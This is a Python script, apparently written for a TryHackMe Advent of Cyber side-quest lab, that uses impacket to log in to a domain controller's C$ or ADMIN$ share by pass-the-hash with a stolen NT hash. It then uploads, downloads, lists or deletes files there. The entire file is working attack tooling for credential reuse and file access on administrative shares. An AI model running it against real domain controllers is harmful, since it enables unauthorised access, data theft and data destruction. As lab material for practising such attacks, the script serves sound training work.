#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Transfer only named files on the in-scope SQ10 SUMMIT-DC C$ share."""

import argparse
import os
from pathlib import Path

from impacket.smbconnection import SMBConnection


parser = argparse.ArgumentParser()
parser.add_argument('action', choices=('upload', 'download', 'stat', 'delete'))
parser.add_argument('remote', help='path relative to C$, using / separators')
parser.add_argument('local', nargs='?', type=Path)
parser.add_argument('--dc-ip', required=True)
parser.add_argument('--dc-name', required=True)
parser.add_argument('--username', required=True)
parser.add_argument('--domain', required=True)
parser.add_argument('--nt-hash-file', required=True, type=Path)
parser.add_argument('--share', choices=('C$', 'ADMIN$'), default='C$')
args = parser.parse_args()
if args.action in ('upload', 'download') and args.local is None:
    parser.error('local path is required')
remote = args.remote.replace('/', '\\')
nthash = args.nt_hash_file.read_text().strip()
if len(nthash) != 32 or any(c not in '0123456789abcdefABCDEF' for c in nthash):
    parser.error('--nt-hash-file must contain one 32-digit hexadecimal NT hash')
conn = SMBConnection(args.dc_name, args.dc_ip, timeout=20)
conn.login(args.username, '', args.domain, nthash=nthash)
try:
    if args.action == 'upload':
        with args.local.open('rb') as src:
            conn.putFile(args.share, remote, src.read)
        print(f'Uploaded {args.local.name} to {args.share}\\{remote}')
    elif args.action == 'download':
        fd = os.open(args.local, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, 'wb') as dst:
            conn.getFile(args.share, remote, dst.write)
        os.chmod(args.local, 0o600)
        print(f'Downloaded {args.share}\\{remote} to {args.local}')
    elif args.action == 'stat':
        for entry in conn.listPath(args.share, remote):
            print(entry.get_longname(), entry.get_filesize(), 'bytes')
    elif args.action == 'delete':
        conn.deleteFile(args.share, remote)
        print(f'Deleted {args.share}\\{remote}')
finally:
    conn.logoff()
